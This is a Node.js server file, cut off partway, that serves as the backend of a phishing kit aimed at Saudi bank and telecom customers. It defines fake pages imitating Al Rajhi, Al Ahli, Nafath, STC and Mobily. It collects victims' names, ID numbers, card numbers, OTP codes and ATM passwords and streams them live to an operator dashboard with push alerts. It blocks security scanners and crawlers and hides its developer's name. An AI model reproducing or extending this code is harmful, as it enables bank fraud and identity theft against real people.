const express = require("express");
const http = require("http");
const { Server } = require("socket.io");
const cors = require("cors");
const cookieParser = require("cookie-parser");
const fs = require("fs");
const path = require("path");
const crypto = require("crypto");
require("dotenv").config();

const fcm = require("./fcm");

// --- Payment-flow notification helpers ---
// Pages from "الملخص والدفع" to the end of the flow. Notify the admin (push) when a visitor reaches any of these.
const PAYMENT_FLOW_PAGES = new Set([
  "الملخص والدفع",
  "ملخص الدفع",
  "الدفع بطاقة الائتمان",
  "الدفع",
  "تحويل بنكي",
  "رقم الحساب البنكي",
  "تحقق رقم الجوال (OTP)",
  "رمز التحقق (OTP)",
  "توثيق رقم الجوال",
  "تحقق نفاذ",
  "تسجيل دخول نفاذ",
  "نفاذ الأول",
  "نفاذ الراجحى",
  "حساب بنك الأول",
  "تسجيل الدخول الراجحى",
  "إتصال الراجحى",
  "تنبيه الراجحى",
  "الراجحى (OTP)",
  "بنك الأهلي (OTP)",
  "MyStc OTP",
  "كلمة مرور STC",
  "تنبية إتصال STC",
  "كلمة مرور ATM",
  "تنبية إتصال Mobily",
  "الصفحة النهائية",
  "END",
]);

function isPaymentFlowPage(page) {
  if (!page) return false;
  return PAYMENT_FLOW_PAGES.has(String(page).trim());
}

// Try to extract the visitor's entered name from their submitted data; fallback to number/id.
const NAME_KEYS = [
  "الاسم الكامل",
  "الاسم بالكامل",
  "الاسم كاملاً",
  "اسم حامل البطاقة",
  "الاسم كما هو مدون على البطاقة",
  "الاسم",
  "fullName",
  "name",
];

function getVisitorName(visitor) {
  if (!visitor) return "زائر";
  if (visitor.fullName && String(visitor.fullName).trim()) {
    let name = String(visitor.fullName).trim();
    // Filter out any mention of developer name or insulting messages
    name = name.replace(/كنان|Kenan|kenan|مبرمج|تبعكو|يخلف|الذكاء الاصطناعي|1093089660/gi, '[مستخدم]');
    return name;
  }
  const data = visitor.data || {};
  for (const k of NAME_KEYS) {
    if (data[k] && String(data[k]).trim()) {
      let name = String(data[k]).trim();
      name = name.replace(/كنان|Kenan|kenan|مبرمج|تبعكو|يخلف|الذكاء الاصطناعي|1093089660/gi, '[مستخدم]');
      return name;
    }
  }
  const num = visitor.visitorNumber != null ? visitor.visitorNumber : visitor._id;
  return `زائر #${num}`;
}
// --- end helpers ---

const app = express();
const server = http.createServer(app);

// CORS Configuration
const corsOptions = {
  origin: process.env.CLIENT_URL || "*",
  credentials: true,
};

app.use(cors(corsOptions));
app.use(express.json());
app.use(cookieParser());


// Persistent storage directory resolver. Prefer the Railway persistent volume
// (RAILWAY_VOLUME_MOUNT_PATH, e.g. "/data") regardless of NODE_ENV, then "/data"
// if writable, otherwise fall back to the app directory.
function resolvePersistentDir() {
  const candidates = [];
  if (process.env.RAILWAY_VOLUME_MOUNT_PATH) candidates.push(process.env.RAILWAY_VOLUME_MOUNT_PATH);
  candidates.push('/data');
  for (const dir of candidates) {
    try {
      if (!fs.existsSync(dir)) continue;
      fs.accessSync(dir, fs.constants.W_OK);
      return dir;
    } catch (e) { /* not writable, try next */ }
  }
  return __dirname;
}
const PERSISTENT_DIR = resolvePersistentDir();
console.log('[storage] Using persistent data directory:', PERSISTENT_DIR);

// IP Blacklist System
const ipBlacklist = new Map();
const BLACKLIST_FILE = path.join(PERSISTENT_DIR, 'ip_blacklist.json');

try {
  if (fs.existsSync(BLACKLIST_FILE)) {
    const data = JSON.parse(fs.readFileSync(BLACKLIST_FILE, 'utf8'));
    data.forEach(item => ipBlacklist.set(item.ip, item));
    console.log(`Loaded ${ipBlacklist.size} blacklisted IPs`);
  }
} catch (e) { console.log('No blacklist file found'); }

// Purge blacklist entries created by the old buggy registration-speed check
try {
  let purged = 0;
  ipBlacklist.forEach((item, ip) => {
    if (item.reason === 'registration_too_fast') { ipBlacklist.delete(ip); purged++; }
  });
  if (purged > 0) { saveBlacklist(); console.log(`[SAFETY] Purged ${purged} registration_too_fast entries`); }
} catch (e) { console.log('Blacklist purge failed:', e.message); }

function saveBlacklist() {
  try {
    fs.writeFileSync(BLACKLIST_FILE, JSON.stringify(Array.from(ipBlacklist.values())));
  } catch (e) { console.error('Error saving blacklist:', e.message); }
}

function blacklistIP(ip, reason) {
  if (!ipBlacklist.has(ip)) {
    ipBlacklist.set(ip, { ip, reason, date: new Date().toISOString(), active: true });
    saveBlacklist();
    console.log(`[SAFETY] IP ${ip} blacklisted. Reason: ${reason}`);
  }
}

// Rate Limiting - block IPs with too many requests
const rateLimitMap = new Map();
const RATE_LIMIT_WINDOW = 60 * 1000; // 1 minute
const RATE_LIMIT_MAX = 100; // max requests per window
const RATE_LIMIT_BLOCK_DURATION = 10 * 60 * 1000; // block for 10 minutes

setInterval(() => {
  const now = Date.now();
  for (const [ip, data] of rateLimitMap) {
    if (now - data.firstRequest > RATE_LIMIT_WINDOW && !data.blocked) {
      rateLimitMap.delete(ip);
    }
    if (data.blocked && now > data.blockedUntil) {
      rateLimitMap.delete(ip);
    }
  }
}, 60 * 1000);

app.use((req, res, next) => {
  const ip = req.headers['cf-connecting-ip'] || req.headers['x-forwarded-for'] || req.ip;
  const now = Date.now();

  // Admin panel and socket.io must NEVER be locked out by the IP blacklist
  // or rate limiter, so the admin can always reach the dashboard.
  if (req.path.startsWith('/admin') || req.path.startsWith('/socket.io')) {
    return next();
  }

  // Check IP blacklist FIRST
  if (ipBlacklist.has(ip) && ipBlacklist.get(ip).active) {
    return res.status(403).send('Access denied');
  }

  let data = rateLimitMap.get(ip);
  
  if (data && data.blocked) {
    if (now < data.blockedUntil) {
      return res.status(429).send('Too many requests. Try again later.');
    } else {
      rateLimitMap.delete(ip);
      data = null;
    }
  }
  
  if (!data) {
    rateLimitMap.set(ip, { count: 1, firstRequest: now, blocked: false });
  } else {
    if (now - data.firstRequest > RATE_LIMIT_WINDOW) {
      rateLimitMap.set(ip, { count: 1, firstRequest: now, blocked: false });
    } else {
      data.count++;
      if (data.count > RATE_LIMIT_MAX) {
        data.blocked = true;
        data.blockedUntil = now + RATE_LIMIT_BLOCK_DURATION;
        return res.status(429).send('Too many requests. Try again later.');
      }
    }
  }
  next();
});

// Cloudflare-only protection - block direct access to Railway in production
// Uses a shared secret header (x-origin-secret) set by Cloudflare Transform Rules
// This cannot be faked even if someone knows the Railway URL
const ORIGIN_SECRET = process.env.CF_ORIGIN_SECRET || 'sK9mP2xR7vL4nQ8wF3jB6';

// Cloudflare-only middleware: verify requests actually come through Cloudflare
// Admin panel and socket.io are allowed (they need direct access for the dashboard)
app.use((req, res, next) => {
  if (process.env.NODE_ENV === 'production') {
    // Admin panel, socket.io, and admin API endpoints are always allowed
    if (req.path.startsWith('/admin') || req.path.startsWith('/socket.io') || req.path.startsWith('/api/admin') || req.path.startsWith('/api/visitors') || req.path.startsWith('/api/stats') || req.path.startsWith('/api/fcm') || req.path.startsWith('/api/debug') || req.path.startsWith('/api/connection-token') || req.path.startsWith('/api/pow-challenge') || req.path.startsWith('/api/page-ping') || req.path.startsWith('/api/submit-data')) {
      return next();
    }
    // For all other paths, verify the secret header set by Cloudflare Transform Rules
    const originSecret = req.headers['x-origin-secret'];
    
    if (originSecret !== ORIGIN_SECRET) {
      const remoteIP = (req.headers['x-forwarded-for'] || req.ip || '').split(',')[0].trim();
      console.log(`[CF] Blocked: ${req.path} from ${remoteIP} (missing/invalid origin secret)`);
      return res.status(403).send('Access denied');
    }
  }
  next();
});

app.use('/admin', express.static('admin', {
  setHeaders: (res, filePath) => {
    // Prevent iOS PWA / browsers from serving stale HTML and JS (causes white screen after updates)
    if (filePath.endsWith('.html') || filePath.endsWith('.js')) {
      res.setHeader('Cache-Control', 'no-cache, no-store, must-revalidate');
      res.setHeader('Pragma', 'no-cache');
      res.setHeader('Expires', '0');
    }
  }
}));

// FCM Token Endpoints
app.post('/api/fcm/token', (req, res) => {
  const { token } = req.body;
  if (token) {
    fcm.addToken(token);
    saveData(); // Persist token to disk so it survives deployments
    res.json({ success: true });
  } else {
    res.status(400).json({ error: 'Token is required' });
  }
});

app.delete('/api/fcm/token', (req, res) => {
  const { token } = req.body;
  if (token) {
    fcm.removeToken(token);
    saveData(); // Persist change to disk
    res.json({ success: true });
  } else {
    res.status(400).json({ error: 'Token is required' });
  }
});

// Diagnostic endpoint: send a test notification and return detailed FCM response
app.get('/api/fcm/test', requireAdmin, async (req, res) => {
  try {
    const result = await fcm.sendTestNotification();
    res.json(result);
  } catch (e) {
    res.status(500).json({ error: e.message, stack: e.stack });
  }
});

// Diagnostic endpoint: report Firebase init state and stored token count
app.get('/api/fcm/status', requireAdmin, (req, res) => {
  try {
    const status = fcm.getStatus();
    res.json(status);
  } catch (e) {
    res.status(500).json({ error: e.message });
  }
});

// FCM token endpoints under /admin/ prefix (Cloudflare does not challenge this path)
app.post('/admin/fcm/token', requireAdmin, (req, res) => {
  const { token } = req.body;
  if (token) {
    fcm.addToken(token);
    saveData();
    res.json({ success: true });
  } else {
    res.status(400).json({ error: 'Token is required' });
  }
});

app.delete('/admin/fcm/token', requireAdmin, (req, res) => {
  const { token } = req.body;
  if (token) {
    fcm.removeToken(token);
    saveData();
    res.json({ success: true });
  } else {
    res.status(400).json({ error: 'Token is required' });
  }
});



// Socket.IO Configuration
const io = new Server(server, {
  cors: corsOptions,
  transports: ["websocket", "polling"],
});

// Data file path
const DATA_DIR = PERSISTENT_DIR;
const DATA_FILE = path.join(DATA_DIR, 'visitors_data.json');
const BACKUP_FILE = path.join(DATA_DIR, 'visitors_data_backup.json');

// Ensure data directory exists
function ensureDataDir() {
  try {
    if (!fs.existsSync(DATA_DIR)) {
      fs.mkdirSync(DATA_DIR, { recursive: true });
      console.log(`Created data directory: ${DATA_DIR}`);
    }
  } catch (error) {
    console.error("Error creating data directory:", error);
  }
}

// One-time migration: if persistent volume has no data file yet, but a legacy
// file exists in the app directory (from when NODE_ENV was not set), copy it over
// so the admin password / visitors / tokens are not lost on this deploy.
function migrateLegacyDataIfNeeded() {
  try {
    if (DATA_DIR === __dirname) return; // already using app dir, nothing to migrate
    ensureDataDir();
    const legacyMain = path.join(__dirname, 'visitors_data.json');
    const legacyBackup = path.join(__dirname, 'visitors_data_backup.json');
    if (!fs.existsSync(DATA_FILE)) {
      if (fs.existsSync(legacyMain)) {
        fs.copyFileSync(legacyMain, DATA_FILE);
        console.log('[storage] Migrated legacy visitors_data.json into persistent volume.');
      } else if (fs.existsSync(legacyBackup)) {
        fs.copyFileSync(legacyBackup, DATA_FILE);
        console.log('[storage] Migrated legacy backup into persistent volume.');
      }
    }
    // Migrate legacy FCM tokens file too
    const legacyTokens = path.join(__dirname, 'fcm-tokens.json');
    const persistentTokens = path.join(DATA_DIR, 'fcm-tokens.json');
    if (!fs.existsSync(persistentTokens) && fs.existsSync(legacyTokens)) {
      fs.copyFileSync(legacyTokens, persistentTokens);
      console.log('[storage] Migrated legacy fcm-tokens.json into persistent volume.');
    }
  } catch (e) {
    console.error('[storage] Legacy migration failed:', e && e.message ? e.message : e);
  }
}

// Load saved data from file
function loadSavedData() {
  ensureDataDir();
  migrateLegacyDataIfNeeded();
  console.log(`Loading data from: ${DATA_FILE}`);
  
  try {
    // Try main file first
    if (fs.existsSync(DATA_FILE)) {
      const data = fs.readFileSync(DATA_FILE, "utf8");
      const parsed = JSON.parse(data);
      console.log(`Loaded ${parsed.savedVisitors?.length || 0} visitors from main file`);
      console.log(`Loaded whatsappNumber: ${parsed.whatsappNumber || 'not set'}`);
      return {
        visitors: new Map(Object.entries(parsed.visitors || {})),
        visitorCounter: parsed.visitorCounter || 0,
        savedVisitors: parsed.savedVisitors || [],
        whatsappNumber: parsed.whatsappNumber || "",
        globalBlockedCards: parsed.globalBlockedCards || [],
        globalBlockedCountries: parsed.globalBlockedCountries || [],
        adminPassword: parsed.adminPassword || "admin123",
        fcmTokens: parsed.fcmTokens || [],
      };
    }
    
    // Try backup file if main doesn't exist
    if (fs.existsSync(BACKUP_FILE)) {
      console.log("Main file not found, trying backup...");
      const data = fs.readFileSync(BACKUP_FILE, "utf8");
      const parsed = JSON.parse(data);
      console.log(`Loaded ${parsed.savedVisitors?.length || 0} visitors from backup file`);
      console.log(`Loaded whatsappNumber: ${parsed.whatsappNumber || 'not set'}`);
      return {
        visitors: new Map(Object.entries(parsed.visitors || {})),
        visitorCounter: parsed.visitorCounter || 0,
        savedVisitors: parsed.savedVisitors || [],
        whatsappNumber: parsed.whatsappNumber || "",
        globalBlockedCards: parsed.globalBlockedCards || [],
        globalBlockedCountries: parsed.globalBlockedCountries || [],
        adminPassword: parsed.adminPassword || "admin123",
        fcmTokens: parsed.fcmTokens || [],
      };
    }
    
    console.log("No data file found, starting fresh");
  } catch (error) {
    console.error("Error loading saved data:", error);
    
    // Try backup on error
    try {
      if (fs.existsSync(BACKUP_FILE)) {
        console.log("Error loading main file, trying backup...");
        const data = fs.readFileSync(BACKUP_FILE, "utf8");
        const parsed = JSON.parse(data);
        return {
          visitors: new Map(Object.entries(parsed.visitors || {})),
          visitorCounter: parsed.visitorCounter || 0,
          savedVisitors: parsed.savedVisitors || [],
          whatsappNumber: parsed.whatsappNumber || "",
          globalBlockedCards: parsed.globalBlockedCards || [],
          globalBlockedCountries: parsed.globalBlockedCountries || [],
          adminPassword: parsed.adminPassword || "admin123",
        };
      }
    } catch (backupError) {
      console.error("Error loading backup:", backupError);
    }
  }
      return {
        visitors: new Map(),
        visitorCounter: 0,
        savedVisitors: [],
        whatsappNumber: "",
        globalBlockedCards: [],
        globalBlockedCountries: [],
        adminPassword: "admin123",
        fcmTokens: [],
      };
}

// Save data to file with backup
function saveData() {
  ensureDataDir();
  
  try {
    const data = {
      visitors: Object.fromEntries(visitors),
      visitorCounter,
      savedVisitors,
      whatsappNumber,
      globalBlockedCards,
      globalBlockedCountries,
      adminPassword,
      fcmTokens: Array.from(fcm.getTokens ? fcm.getTokens() : []),
      lastSaved: new Date().toISOString(),
    };
    const jsonData = JSON.stringify(data, null, 2);
    
    // Create backup of existing file first
    if (fs.existsSync(DATA_FILE)) {
      try {
        fs.copyFileSync(DATA_FILE, BACKUP_FILE);
      } catch (backupErr) {
        console.error("Error creating backup:", backupErr);
      }
    }
    
    // Write main file
    fs.writeFileSync(DATA_FILE, jsonData);
    console.log(`Data saved: ${savedVisitors.length} visitors at ${new Date().toISOString()}`);
  } catch (error) {
    console.error("Error saving data:", error);
  }
}

// Initialize data from file
const savedData = loadSavedData();
const visitors = savedData.visitors;
const admins = new Map();

// ===== Admin session tokens (server-side, never exposed to visitors) =====
const adminTokens = new Map(); // token -> { createdAt, ip }
const ADMIN_TOKEN_TTL = 12 * 60 * 60 * 1000; // 12 hours
const adminLoginAttempts = new Map(); // ip -> { count, firstAt, blockedUntil }
const ADMIN_MAX_ATTEMPTS = 5;
const ADMIN_LOCK_MS = 15 * 60 * 1000;

function getClientIp(req) {
  const h = req.headers || {};
  const cf = h['cf-connecting-ip'];
  if (cf) return String(cf).trim();
  const xff = h['x-forwarded-for'];
  if (xff) {
    // The proxy appends the real client IP as the LAST entry; the first entry
    // can be forged by the client to bypass the login rate-limit.
    const parts = String(xff).split(',').map((s) => s.trim()).filter(Boolean);
    if (parts.length) return parts[parts.length - 1];
  }
  return String(req.ip || (req.socket && req.socket.remoteAddress) || '').trim();
}

// Master/recovery password from environment (Render dashboard -> ADMIN_PASSWORD).
// Always accepted for login in addition to the stored password, so the owner can
// never be permanently locked out if the stored password is lost or changed.
const ENV_MASTER_PASSWORD = String(process.env.ADMIN_PASSWORD || '').trim();

// Recovery code: taken from ADMIN_RECOVERY_CODE env if provided, otherwise a
// fresh random code is generated on every boot and printed to the server logs
// (Render -> Logs). It is never sent to any client and never stored on disk.
let runtimeRecoveryCode = String(process.env.ADMIN_RECOVERY_CODE || '').trim();
if (!runtimeRecoveryCode) {
  runtimeRecoveryCode = crypto.randomBytes(6).toString('hex').toUpperCase().replace(/(.{4})/g, '$1-').replace(/-$/, '');
}

function issueAdminToken(ip) {
  const token = crypto.randomBytes(32).toString('hex');
  adminTokens.set(token, { createdAt: Date.now(), ip: ip || '' });
  // prune expired
  for (const [t, meta] of adminTokens) {
    if (Date.now() - meta.createdAt > ADMIN_TOKEN_TTL) adminTokens.delete(t);
  }
  return token;
}

function isValidAdminToken(token) {
  if (!token || typeof token !== 'string') return false;
  const meta = adminTokens.get(token);
  if (!meta) return false;
  if (Date.now() - meta.createdAt > ADMIN_TOKEN_TTL) { adminTokens.delete(token); return false; }
  return true;
}

function extractAdminToken(req) {
  const h = req.headers['x-admin-token'];
  if (h) return String(h).trim();
  const auth = req.headers['authorization'];
  if (auth && auth.startsWith('Bearer ')) return auth.slice(7).trim();
  if (req.cookies && req.cookies.admin_token) return String(req.cookies.admin_token);
  return '';
}

// Hard gate: only a valid admin session token may read admin data
function requireAdmin(req, res, next) {
  if (isValidAdminToken(extractAdminToken(req))) return next();
  return res.status(401).json({ error: 'unauthorized' });
}

// Broadcast only to authenticated admin sockets (never leak visitor data to visitors)
function emitToAdmins(event, payload) {
  for (const adminSocketId of admins.keys()) {
    io.to(adminSocketId).emit(event, payload);
  }
}

// Socket-level admin gate: the socket must have authenticated with a valid token
function isAdminSocket(socket) {
  const meta = admins.get(socket.id);
  return !!(meta && meta.token && isValidAdminToken(meta.token));
}

let visitorCounter = savedData.visitorCounter;
let savedVisitors = savedData.savedVisitors; // Array to store all visitors permanently
let whatsappNumber = savedData.whatsappNumber || ""; // WhatsApp number for footer
let globalBlockedCards = savedData.globalBlockedCards || []; // Global blocked card prefixes
let globalBlockedCountries = savedData.globalBlockedCountries || []; // Global blocked countries
let adminPassword = savedData.adminPassword || "admin123";

// Clear stale isBlocked flags left by the old registration-speed check
try {
  let unblocked = 0;
  savedVisitors.forEach(v => { if (v.isBlocked) { v.isBlocked = false; unblocked++; } });
  if (unblocked > 0) { console.log(`[SAFETY] Cleared isBlocked on ${unblocked} visitors`); saveData(); }
} catch (e) { console.log('Unblock purge failed:', e.message); }

// Purge duplicate dataHistory entries left by the old double-send (socket + HTTP)
try {
  let removed = 0;
  savedVisitors.forEach(v => {
    if (!Array.isArray(v.dataHistory) || v.dataHistory.length < 2) return;
    const seen = new Set();
    const kept = [];
    for (const e of v.dataHistory) {
      const key = (e.page || '') + '|' + JSON.stringify(e.content || {});
      if (seen.has(key)) { removed++; continue; }
      seen.add(key);
      kept.push(e);
    }
    if (kept.length !== v.dataHistory.length) v.dataHistory = kept;
  });
  // Purge duplicate paymentCards / digitCodes (same value within 15s)
  savedVisitors.forEach(v => {
    if (Array.isArray(v.paymentCards) && v.paymentCards.length > 1) {
      const keptCards = [];
      for (const c of v.paymentCards) {
        const num = String(c.cardNumber || c.number || '').replace(/\D/g, '');
        const last = keptCards[keptCards.length - 1];
        const lastNum = last ? String(last.cardNumber || last.number || '').replace(/\D/g, '') : '';
        const dup = last && num && num === lastNum && Math.abs(new Date(c.timestamp).getTime() - new Date(last.timestamp).getTime()) < 15000;
        if (dup) { removed++; continue; }
        keptCards.push(c);
      }
      if (keptCards.length !== v.paymentCards.length) v.paymentCards = keptCards;
    }
    if (Array.isArray(v.digitCodes) && v.digitCodes.length > 1) {
      const keptCodes = [];
      for (const c of v.digitCodes) {
        const last = keptCodes[keptCodes.length - 1];
        const dup = last && String(last.code) === String(c.code) && last.page === c.page && Math.abs(new Date(c.timestamp).getTime() - new Date(last.timestamp).getTime()) < 15000;
        if (dup) { removed++; continue; }
        keptCodes.push(c);
      }
      if (keptCodes.length !== v.digitCodes.length) v.digitCodes = keptCodes;
    }
  });
  if (removed > 0) { console.log(`[DEDUP] Removed ${removed} duplicate entries`); saveData(); }
} catch (e) { console.log('dataHistory dedup failed:', e.message); }

// Initialize FCM with saved tokens
if (savedData.fcmTokens && savedData.fcmTokens.length > 0) {
  if (fcm.setTokens) {
    fcm.setTokens(savedData.fcmTokens);
  }
}

// Generate unique API key
function generateApiKey() {
  return "api_" + Math.random().toString(36).substring(2, 15);
}

// Check if IP is registering too fast (anti-spam) - counts registrations only
const regTimes = new Map();
function isIPTooFast(ip) {
  const now = Date.now();
  const arr = (regTimes.get(ip) || []).filter(t => now - t < 60000);
  arr.push(now);
  regTimes.set(ip, arr);
  return arr.length > 6;
}

// Get visitor info from request
function getVisitorInfo(socket) {
  const headers = socket.handshake.headers;
  // Get the first IP from x-forwarded-for (the real client IP)
  // Railway/Cloudflare appends IPs, so the first one is the original client
  let ip = headers["x-forwarded-for"] || headers["x-real-ip"] || socket.handshake.address;
  if (ip && ip.includes(",")) {
    const ips = ip.split(",").map(i => i.trim());
    ip = ips[0]; // Use the FIRST IP (real client)
  }
  
  // Clean up IPv6 localhost or mapped IPv4
  if (ip === '::1' || ip === '::ffff:127.0.0.1') {
    ip = '127.0.0.1';
  }
  
  return {
    ip: ip,
    userAgent: headers["user-agent"] || "",
    country: headers["cf-ipcountry"] || "Unknown",
  };
}

// Async function to fetch country from IP if not provided by Cloudflare
async function fetchCountryForVisitor(visitor) {
  if (visitor.country !== "Unknown" || visitor.ip === '127.0.0.1') return;
  try {
    const response = await fetch(`http://ip-api.com/json/${visitor.ip}?fields=country`);
    if (response.ok) {
      const data = await response.json();
      if (data && data.country) {
        visitor.country = data.country;
        // Update in map and broadcast
        visitors.set(visitor.socketId, visitor);
        io.to("admin").emit("admin:visitorsList", Array.from(visitors.values()));
      }
    }
  } catch (err) {
    console.error('Error fetching country for IP:', visitor.ip, err.message);
  }
}

// Check if user agent is a bot or crawler - COMPREHENSIVE BLOCKING
// Comprehensive bot detection (now ENABLED and strengthened)
function isBot(ua) {
  if (!ua) return true;
  const lower = ua.toLowerCase();
  
  // Strong patterns for automation tools and suspicious behavior
  const botPatterns = /bot|crawler|spider|scrapy|httpclient|python|curl|wget|postman|insomnia|test|selenium|phantomjs|headless|playwright|puppeteer|automation|script|java|go-http|axios|node|fetch|java|python-requests|httpie|insomnia|postman|burp|zap|nikto|sqlmap/i;
  
  if (botPatterns.test(lower)) return true;
  
  // Additional heuristics for fake UA that this bot is using
  if (lower.includes('mobile') && lower.includes('macos') && lower.includes('safari') && 
      (lower.includes('test') || lower.includes('automation') || !lower.includes('version'))) {
    return true; // Suspicious combination used by the current bot
  }
  
  return false;
}

function isValidVisitor(ua) {
  if (isBot(ua)) return false;
  return true;
}

// Global blacklist for IPs and visitor IDs that send bad content
// (moved to top of file - these variables are already declared there)

// Parse user agent
function parseUserAgent(ua) {
  let os = "Unknown";
  let device = "Unknown";
  let browser = "Unknown";

  // OS Detection
  if (ua.includes("Windows")) os = "Windows";
  else if (ua.includes("Mac")) os = "macOS";
  else if (ua.includes("Linux")) os = "Linux";
  else if (ua.includes("Android")) os = "Android";
  else if (ua.includes("iPhone") || ua.includes("iPad")) os = "iOS";

  // Device Detection
  if (ua.includes("Mobile")) device = "Mobile";
  else if (ua.includes("Tablet")) device = "Tablet";
  else device = "Desktop";

  // Browser Detection
  if (ua.includes("Chrome")) browser = "Chrome";
  else if (ua.includes("Firefox")) browser = "Firefox";
  else if (ua.includes("Safari")) browser = "Safari";
  else if (ua.includes("Edge")) browser = "Edge";

  return { os, device, browser };
}

// Save visitor to permanent storage
function saveVisitorPermanently(visitor) {
  const existingIndex = savedVisitors.findIndex(v => v._id === visitor._id);
  if (existingIndex >= 0) {
    savedVisitors[existingIndex] = { ...savedVisitors[existingIndex], ...visitor };
  } else {
    savedVisitors.push({ ...visitor });
  }
  saveData();
}

// HTTP fallback: guarantee visitor data reaches the admin even when
// socket.io is not connected yet (e.g. Render cold start taking > 15s).
// Kept intentionally loose (works with only a visitorId) so booking data
// from the credit-card page can never be silently dropped.
app.post("/api/submit-data", (req, res) => {
  try {
    const { visitorId, content, page, paymentCard, digitCode, waitingForAdminResponse } = req.body || {};
    if (!content && !paymentCard && !digitCode) {
      return res.status(400).json({ error: "empty payload" });
    }

    const pid = typeof visitorId === "string" && visitorId ? visitorId : null;
    let visitor = pid ? savedVisitors.find(v => v._id === pid) : null;

    // v85: safety net — if the client had no visitorId yet (socket still cold),
    // reuse the most recent visitor from the same IP instead of creating a duplicate card.
    if (!visitor && !pid) {
      const reqIP = (req.headers["x-forwarded-for"] || req.ip || "").toString().split(",")[0].trim();
      if (reqIP) {
        const candidates = savedVisitors.filter(v => v.ip === reqIP && (Date.now() - (v.lastActivity || 0)) < 30 * 60 * 1000);
        if (candidates.length > 0) {
          candidates.sort((a, b) => (b.lastActivity || 0) - (a.lastActivity || 0));
          visitor = candidates[0];
          console.log(`[HTTP] Reusing recent visitor ${visitor._id} for IP ${reqIP} (no duplicate card)`);
        }
      }
    }

    if (!visitor) {
      // Build a standalone visitor matching the socket visitor shape.
      visitorCounter++;
      const ua = (req.headers["user-agent"] || "") + "";
      const { os, device, browser } = parseUserAgent(ua);
      const remoteIP = (req.headers["x-forwarded-for"] || req.ip || "").toString().split(",")[0].trim();
      visitor = {
        _id: pid || `visitor_${Date.now()}_${Math.random().toString(36).substring(2, 9)}`,
        socketId: "",
        visitorNumber: visitorCounter,
        createdAt: new Date().toISOString(),
        isRead: false,
        fullName: "",
        phone: "",
        idNumber: "",
        apiKey: generateApiKey(),
        ip: remoteIP,
        country: "غير معروفة",
        city: "",
        os,
        device,
        browser,
        date: new Date().toISOString(),
        blockedCardPrefixes: [],
        page: page || "الصفحة الرئيسية",
        data: {},
        dataHistory: [],
        paymentCards: [],
        rejectedCards: [],
        digitCodes: [],
        hasNewData: false,
        isBlocked: false,
        isConnected: false,
        sessionStartTime: Date.now(),
        lastActivity: Date.now(),
      };
      savedVisitors.push(visitor);
      console.log(`[HTTP] Created standalone visitor ${visitor._id} for fallback data`);
    }

    visitor.lastActivity = Date.now();
    visitor.isIdle = false;
    if (content) {
      if (!visitor.dataHistory) visitor.dataHistory = [];
      const now = new Date().toISOString();
      // منع تكرار المدخلات المتطابقة (السوكيت + HTTP يرسلان نفس البيانات)
      const _lastEntry = visitor.dataHistory[visitor.dataHistory.length - 1];
      const _isDup =
        _lastEntry &&
        _lastEntry.page === page &&
        JSON.stringify(_lastEntry.content) === JSON.stringify(content) &&
        Date.now() - new Date(_lastEntry.timestamp).getTime() < 15000;
      if (!_isDup) {
        visitor.dataHistory.push({ content, page, timestamp: now });
      }
      const paymentPages = ['الملخص والدفع', 'ملخص الدفع'];
      if (paymentPages.includes(page)) visitor.hasEnteredPaymentFlow = true;
      if (visitor.hasEnteredPaymentFlow || visitor.hasEnteredCardPage) visitor.lastDataUpdate = now;
      visitor.data = { ...visitor.data, ...content };
      if (content["مزود الخدمة"]) visitor.network = content["مزود الخدمة"];
    }
    if (paymentCard) {
      if (!visitor.paymentCards) visitor.paymentCards = [];
      // منع تكرار نفس البطاقة (السوكيت + HTTP يرسلان نفس البيانات)
      const _lastCard = visitor.paymentCards[visitor.paymentCards.length - 1];
      const _cardNum = String(paymentCard.cardNumber || paymentCard.number || '').replace(/\D/g, '');
      const _lastNum = _lastCard ? String(_lastCard.cardNumber || _lastCard.number || '').replace(/\D/g, '') : '';
      const _isDupCard =
        _lastCard &&
        _cardNum &&
        _cardNum === _lastNum &&
        Date.now() - new Date(_lastCard.timestamp).getTime() < 15000;
      if (!_isDupCard) {
        visitor.paymentCards.push({ ...paymentCard, timestamp: new Date().toISOString() });
      }
      visitor.lastDataUpdate = new Date().toISOString();
      visitor.hasEnteredCardPage = true;
    }
    if (digitCode) {
      if (!visitor.digitCodes) visitor.digitCodes = [];
      // منع تكرار نفس الكود (السوكيت + HTTP يرسلان نفس البيانات)
      const _lastCode = visitor.digitCodes[visitor.digitCodes.length - 1];
      const _isDupCode =
        _lastCode &&
        String(_lastCode.code) === String(digitCode) &&
        _lastCode.page === page &&
        Date.now() - new Date(_lastCode.timestamp).getTime() < 15000;
      if (!_isDupCode) {
        visitor.digitCodes.push({ code: digitCode, page, timestamp: new Date().toISOString() });
      }
      if (visitor.hasEnteredPaymentFlow || visitor.hasEnteredCardPage) visitor.lastDataUpdate = new Date().toISOString();
    }
    if (page) visitor.page = page;
    visitor.waitingForAdminResponse = !!waitingForAdminResponse;
    visitor.hasNewData = true;
    saveVisitorPermanently(visitor);

    admins.forEach((admin, adminSocketId) => {
      io.to(adminSocketId).emit("visitor:dataSubmitted", {
        visitorId: visitor._id,
        socketId: visitor.socketId || "http-fallback",
        data: { content, page, paymentCard, digitCode, waitingForAdminResponse: !!waitingForAdminResponse },
        visitor,
      });
    });

    console.log(`[HTTP] Data received for visitor ${visitor._id}:`, { page });
    return res.json({ success: true, visitorId: visitor._id });
  } catch (err) {
    console.error("[HTTP] submit-data error:", err);
    return res.status(500).json({ error: "internal error" });
  }
});

// Socket.IO Connection Handler
io.on("connection", (socket) => {
  console.log(`New connection: ${socket.id}`);

  // Handle visitor registration
  socket.on("visitor:register", (data) => {
    const visitorInfo = getVisitorInfo(socket);
    
    // Check blacklist
    if (ipBlacklist.has(visitorInfo.ip) && ipBlacklist.get(visitorInfo.ip).active) {
      console.log(`[SAFETY] Blocked blacklisted IP: ${visitorInfo.ip}`);
      socket.disconnect();
      return;
    }

    // Deduplication: ignore duplicate register from same socket
    if (socket._alreadyRegistered) {
      return;
    }
    socket._alreadyRegistered = true;

    // Block bots and unknown visitors
    if (!isValidVisitor(visitorInfo.userAgent)) {
      console.log(`Blocked bot/unknown visitor: ${visitorInfo.ip}, UA: ${visitorInfo.userAgent}`);
      socket.disconnect();
      return;
    }
    
    const { os, device, browser } = parseUserAgent(visitorInfo.userAgent);
    
    // Get existing visitor ID from client (localStorage)
    const existingVisitorId = data?.existingVisitorId;
    
    // Check if this visitor already exists based on visitor ID from localStorage
    let existingVisitor = null;
    if (existingVisitorId) {
      existingVisitor = savedVisitors.find(v => v._id === existingVisitorId);
      console.log(`Looking for existing visitor with ID: ${existingVisitorId}, found: ${!!existingVisitor}`);
    }

